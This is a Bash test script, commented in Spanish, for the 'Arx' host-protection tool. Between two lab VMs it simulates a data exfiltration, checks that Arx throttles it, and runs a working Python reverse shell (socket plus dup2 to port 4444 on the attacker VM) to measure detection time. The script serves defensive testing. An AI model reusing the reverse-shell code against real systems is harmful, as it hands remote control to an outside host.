#!/usr/bin/env bash
# Lab de red en tiempo real (W4) con el servicio real en una VM Lima, en --enforce, y el atacante en arx-attacker:
#   1. paquete de este árbol; el registro de conexiones nuevas (NFLOG, grupo 8) está en marcha;
#   2. exfiltración: un servicio que atiende la red aprende lo poco que envía y pasa a vigilado; después alguien se
#      lleva datos sin parar (5 MB/s): Arx lo ve en dos ventanas de 5 min, limita su salida en el núcleo a 1 MB/s
#      (el servicio sigue respondiendo, despacio) y `arx undo` lo devuelve;
#   3. una reverse shell sin ejecutar nada (un intérprete que YA corría abre un socket y pone en él su entrada y su
#      salida): la conexión nueva despierta el barrido y se detecta en segundos, no al barrido siguiente (30 s).
#
#   bash lab/network-lab.sh        ARX_LIMA_VM=arx-deb13 bash lab/network-lab.sh
#   ARX_NETLAB_SKIP_EXFIL=1 bash lab/network-lab.sh      (solo la parte 3: ~2 min en vez de ~25)
set -uo pipefail
cd "$(dirname "$0")/.."
VM=${ARX_LIMA_VM:-arx-victim}
ATT=arx-attacker
PASS=0; FAIL=0
step() { printf '\n▸ %s\n' "$1"; }
pass() { echo "  ✓ $1"; PASS=$((PASS + 1)); }
fail() { echo "  ✗ $1"; FAIL=$((FAIL + 1)); }
check() { local name=$1; shift; if "$@"; then pass "$name"; else fail "$name"; fi; }
vm() { limactl shell "$VM" sudo bash -c "$1"; }
att() { limactl shell "$ATT" sudo bash -c "$1"; }
waitfor() { local t=$1; shift; for _ in $(seq "$t"); do "$@" >/dev/null 2>&1 && return 0; sleep 1; done; return 1; }
# deshacer como el operador root (la API de `arx undo`; la orden pide la palabra y, sin terminal, esperaría)
undo_py() {   # undo_py PATRÓN_DE_PYTHON → deshace lo que casa con él en id, detalle, IP o cuenta
    echo "import sys, re; sys.path.insert(0, '/usr/lib/arx/arx.pyz'); from arx.modules import response
for u in response.undoable():
    if re.search(r'$1', ' '.join(str(u.get(k) or '') for k in ('id', 'detail', 'ip', 'user', 'kind'))):
        print(response.undo(u['id']))"
}
V=$(limactl shell "$VM" hostname -I | awk '{print $1}')
A=$(limactl shell "$ATT" hostname -I | awk '{print $1}')
SVC=arxlab-exfil.service
CG=system.slice/$SVC
PORT=8097

cleanup() {
    att "systemctl stop arxlab-dl arxlab-listen 2>/dev/null; true" >/dev/null 2>&1
    vm "systemctl stop arxlab-exfil arxlab-rs arxlab-rs2 2>/dev/null; rm -f /etc/systemd/system/$SVC; systemctl daemon-reload
        python3 -c \"$(undo_py "arxlab|$A")\" >/dev/null 2>&1
        python3 - <<'PY'
import json
p = '/etc/arx/config.json'
try:
    c = json.load(open(p))
except (OSError, ValueError):
    raise SystemExit
for k in ('profile_observe_days', 'profile_jitter_days'):
    c.pop(k, None)
json.dump(c, open(p, 'w'), indent=2)
PY
        rm -rf /srv/arxlab-net; true" >/dev/null 2>&1
}
trap cleanup EXIT

step "1. Arx de este árbol ($VM, $V) y el atacante ($ATT, $A)"
vm "rm -rf /tmp/arxsrc; mkdir -p /tmp/arxsrc"
git archive HEAD src packaging | limactl shell "$VM" sudo tar xf - -C /tmp/arxsrc
vm "DEBIAN_FRONTEND=noninteractive apt-get -o DPkg::Lock::Timeout=300 install -y -qq auditd >/dev/null 2>&1"
check "paquete construido e instalado" vm "cd /tmp/arxsrc && packaging/build-deb.sh >/dev/null 2>&1 && \
    DEBIAN_FRONTEND=noninteractive dpkg -i dist/arx_all.deb >/dev/null 2>&1 && systemctl is-active -q arx"
check "guardián en --enforce" vm "systemctl cat arx | grep -q 'guard --enforce'"
# lo que una pasada anterior decidió sobre lo del lab se olvida (E5: lo deshiciste → no volvería a actuar), y la
# observación de los servicios NUEVOS dura minutos (solo en el lab; se quita al terminar)
vm "systemctl stop arx; python3 - <<'PY'
import json
c = json.load(open('/etc/arx/config.json'))
c['profile_observe_days'] = 0.004      # ~6 min
c['profile_jitter_days'] = 0
json.dump(c, open('/etc/arx/config.json', 'w'), indent=2)
for path, key in (('/var/lib/arx/findings.json', None), ('/var/lib/arx/decisions.json', 'reverted'),
                  ('/var/lib/arx/profiles.json', 'subjects'), ('/var/lib/arx/exfil.json', 'svc')):
    try:
        d = json.load(open(path))
    except (OSError, ValueError):
        continue
    box = d.get(key, {}) if key else d
    for k in [k for k, v in box.items() if 'arxlab' in k or 'arxlab' in json.dumps(v) or '$A' in json.dumps(v)]:
        box.pop(k)
    json.dump(d, open(path, 'w'))
PY
python3 -c \"$(undo_py "$A")\" >/dev/null 2>&1
systemctl reset-failed arx; systemctl start arx"
# del arx de ahora (su invocación), no de una pasada anterior en la misma VM
check "conexiones nuevas por NFLOG" waitfor 60 vm "journalctl --no-pager \
    _SYSTEMD_INVOCATION_ID=\$(systemctl show -p InvocationID --value arx) | grep -Eq 'NFLOG'"
check "regla de registro en la tabla de Arx" vm "nft list table inet arx | grep -q 'arxnew:'"

if [ -z "${ARX_NETLAB_SKIP_EXFIL:-}" ]; then
step "2. exfiltración: un servicio que aprende y luego saca datos sin parar"
vm "mkdir -p /srv/arxlab-net && cat > /srv/arxlab-net/server.py <<'PY'
import socketserver
CHUNK = b'\\0' * 65536

class H(socketserver.StreamRequestHandler):
    def handle(self):
        line = self.rfile.readline(4096).decode('latin-1')
        while self.rfile.readline(4096) not in (b'\\r\\n', b'\\n', b''):
            pass
        if ' /dump ' in line:
            self.wfile.write(b'HTTP/1.0 200 OK\\r\\nContent-Type: application/octet-stream\\r\\n\\r\\n')
            try:
                while True:
                    self.wfile.write(CHUNK)
            except OSError:
                return
        self.wfile.write(b'HTTP/1.0 200 OK\\r\\nContent-Length: 3\\r\\n\\r\\nok\\n')

class S(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True

S(('0.0.0.0', $PORT), H).serve_forever()
PY
cat > /etc/systemd/system/$SVC <<'UNIT'
[Unit]
Description=Arx lab: a small network service
[Service]
ExecStart=/usr/bin/python3 /srv/arxlab-net/server.py
DynamicUser=yes
UNIT
systemctl daemon-reload; systemctl restart arxlab-exfil"
check "el servicio responde desde el atacante" waitfor 30 att "curl -s --max-time 3 http://$V:$PORT/ping | grep -q ok"
# un poco de tráfico normal mientras observa
att "systemctl stop arxlab-ping 2>/dev/null; systemd-run -q --unit=arxlab-ping --collect bash -c \
    'while true; do curl -s --max-time 3 http://$V:$PORT/ping >/dev/null; sleep 5; done'"
check "Arx lo perfila (observando)" waitfor 240 vm "python3 -c \"
import json,sys; s=json.load(open('/var/lib/arx/profiles.json'))['subjects'].get('$CG') or {}
sys.exit(0 if s.get('status') in ('observing', 'watching') else 1)\""
check "y cuenta lo que envía en el núcleo (contador por servicio)" waitfor 180 vm "nft list chain inet arx exfil | grep -q '$CG'"
check "observación terminada: vigilado" waitfor 900 vm "python3 -c \"
import json,sys; s=json.load(open('/var/lib/arx/profiles.json'))['subjects'].get('$CG') or {}
sys.exit(0 if s.get('status') == 'watching' else 1)\""
att "systemctl stop arxlab-ping 2>/dev/null; true"
rate() {   # bytes/s que el servicio envía, medidos en su contador del núcleo durante 10 s
    vm "python3 - <<'PY'
import hashlib, json, subprocess, time
name = 'tx_' + hashlib.sha256(b'$CG').hexdigest()[:12]
def read():
    d = json.loads(subprocess.run(['nft', '-j', 'list', 'counters', 'table', 'inet', 'arx'], capture_output=True,
                                  text=True).stdout)
    return next(int(x['counter']['bytes']) for x in d['nftables'] if x.get('counter', {}).get('name') == name)
a = read(); time.sleep(10); print(int((read() - a) / 10))
PY"
}
T0=$(date +%s)
N0=$(vm "wc -l < /var/lib/arx/incidents.jsonl")   # solo cuenta lo de ahora: el registro guarda pasadas anteriores
att "systemctl stop arxlab-dl 2>/dev/null; systemd-run -q --unit=arxlab-dl --collect \
    curl -s --limit-rate 5M -o /dev/null http://$V:$PORT/dump"
sleep 15
r0=$(rate); echo "    salida del servicio: $((r0 / 1024)) KB/s"
check "la descarga sale a ~5 MB/s" test "$r0" -gt 3000000
check "incidente de exfiltración (alto)" waitfor 1200 vm "tail -n +$((N0 + 1)) /var/lib/arx/incidents.jsonl | \
    grep '\"finding_kind\": \"exfiltration\"' | grep -q '$SVC'"
echo "    (detectado a los $(( $(date +%s) - T0 )) s; dos ventanas de 5 min por encima de lo aprendido)"
check "su salida, limitada en el núcleo" waitfor 30 vm "nft list chain inet arx exfil | grep -q 'arx-exfil-'"
sleep 12
r1=$(rate); echo "    con el límite: $((r1 / 1024)) KB/s"
# testigo: algo sale (más de 100 KB/s): el servicio sigue y la medida corrió
check "limitada a ~1 MB/s (sigue funcionando, despacio)" test "$r1" -lt 1500000 -a "$r1" -gt 100000
check "el límite va antes del contador (lo descartado no cuenta)" vm "nft list chain inet arx exfil | \
    awk '/limit rate over/ {l=NR} /counter name/ {c=NR} END {exit !(l && c && l < c)}'"
check "arx undo lo lista" vm "arx undo 2>/dev/null | grep -q '$SVC\\|arxlab-exfil'"
vm "python3 -c \"$(undo_py arxlab-exfil)\"" >/dev/null 2>&1
# testigo: nft lista la tabla de Arx (si no, «no está la regla» no dice nada)
check "arx undo quita el límite" waitfor 20 vm "t=\$(nft list table inet arx) && ! grep -q 'arx-exfil-' <<<\"\$t\""
sleep 12
r2=$(rate); echo "    sin el límite: $((r2 / 1024)) KB/s"
check "y vuelve a su velocidad" test "$r2" -gt 3000000
att "systemctl stop arxlab-dl 2>/dev/null; true"
fi

step "3. reverse shell de un intérprete que ya corría: se ve al abrirse la conexión"
att "systemctl stop arxlab-listen 2>/dev/null; systemd-run -q --unit=arxlab-listen --collect python3 -c '
import socket, time
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); s.bind((\"0.0.0.0\", 4444)); s.listen(4)
while True:
    c, _ = s.accept(); time.sleep(300)
'"
sleep 2
N1=$(vm "wc -l < /var/lib/arx/incidents.jsonl")
vm "mkdir -p /srv/arxlab-net; cat > /srv/arxlab-net/rs.py <<'PY'
import os, socket, sys, time
time.sleep(20)                       # corre ya: nada se ejecuta después (el barrido de procesos no ve nada nuevo)
t = time.time()
s = socket.create_connection((sys.argv[1], 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
open('/run/arxlab-rs.t', 'w').write(repr(t))
time.sleep(120)
PY
mkdir -p /srv/arxlab-net; chmod a+rx /srv/arxlab-net /srv/arxlab-net/rs.py; rm -f /run/arxlab-rs.t
systemctl stop arxlab-rs 2>/dev/null; systemd-run -q --unit=arxlab-rs --collect python3 /srv/arxlab-net/rs.py $A"
check "la reverse shell conecta" waitfor 40 vm "test -s /run/arxlab-rs.t"
check "incidente de reverse shell" waitfor 40 vm "tail -n +$((N1 + 1)) /var/lib/arx/incidents.jsonl | \
    grep '\"finding_kind\": \"reverse_shell\"' | grep -q '$A'"
lat=$(vm "python3 - <<'PY'
import json, datetime
t = float(open('/run/arxlab-rs.t').read())
rows = [json.loads(l) for l in open('/var/lib/arx/incidents.jsonl') if '\"reverse_shell\"' in l and '$A' in l]
at = datetime.datetime.fromisoformat(rows[-1]['at']).timestamp()
print(round(at - t, 1))
PY")
echo "    detectada a los ${lat} s de abrirse la conexión"
check "en segundos, no al barrido siguiente (≤ 12 s)" python3 -c "import sys; sys.exit(0 if 0 <= float('$lat') <= 12 else 1)"
# testigo: cada rama dice algo que se vio: el destino en la tabla, systemd con la unidad parada o el proceso en T
check "contenida: el destino cortado o el intérprete parado" waitfor 30 vm "nft list table inet arx | grep -q '$A' || \
    { s=\$(systemctl show -p ActiveState --value arxlab-rs) && { [ \"\$s\" = inactive ] || [ \"\$s\" = failed ]; }; } || \
    grep -q '^State:.*T' /proc/\$(systemctl show -p MainPID --value arxlab-rs)/status"

step "4. otra reverse shell al MISMO destino, de otro usuario (nobody), en la ventana de deduplicado"
# el bloqueo del destino de la primera se levanta: así la segunda conecta (y se ve si Arx la detecta por sí misma)
vm "python3 -c \"$(undo_py "$A")\" >/dev/null 2>&1; rm -f /run/arxlab-rs.t; mkdir -p /run/arxlab; chmod 777 /run/arxlab
    sed -i 's|/run/arxlab-rs.t|/run/arxlab/rs2.t|' /srv/arxlab-net/rs.py
    systemctl stop arxlab-rs2 2>/dev/null; systemd-run -q --unit=arxlab-rs2 --collect -p User=nobody python3 /srv/arxlab-net/rs.py $A"
N2=$(vm "wc -l < /var/lib/arx/incidents.jsonl")
check "la segunda conecta" waitfor 40 vm "test -s /run/arxlab/rs2.t"
check "incidente de la segunda" waitfor 40 vm "tail -n +$((N2 + 1)) /var/lib/arx/incidents.jsonl | \
    grep '\"finding_kind\": \"reverse_shell\"' | grep -q '$A'"
lat2=$(vm "python3 - <<'PY'
import json, datetime
t = float(open('/run/arxlab/rs2.t').read())
rows = [json.loads(l) for l in open('/var/lib/arx/incidents.jsonl') if '\"reverse_shell\"' in l and '$A' in l]
print(round(datetime.datetime.fromisoformat(rows[-1]['at']).timestamp() - t, 1))
PY")
echo "    detectada a los ${lat2} s (otro usuario, mismo destino)"
check "también en segundos" python3 -c "import sys; sys.exit(0 if 0 <= float('$lat2') <= 12 else 1)"
vm "systemctl stop arxlab-rs2 2>/dev/null; rm -rf /run/arxlab"

echo
echo "network-lab: $PASS ok, $FAIL fallos"
[ "$FAIL" = 0 ]
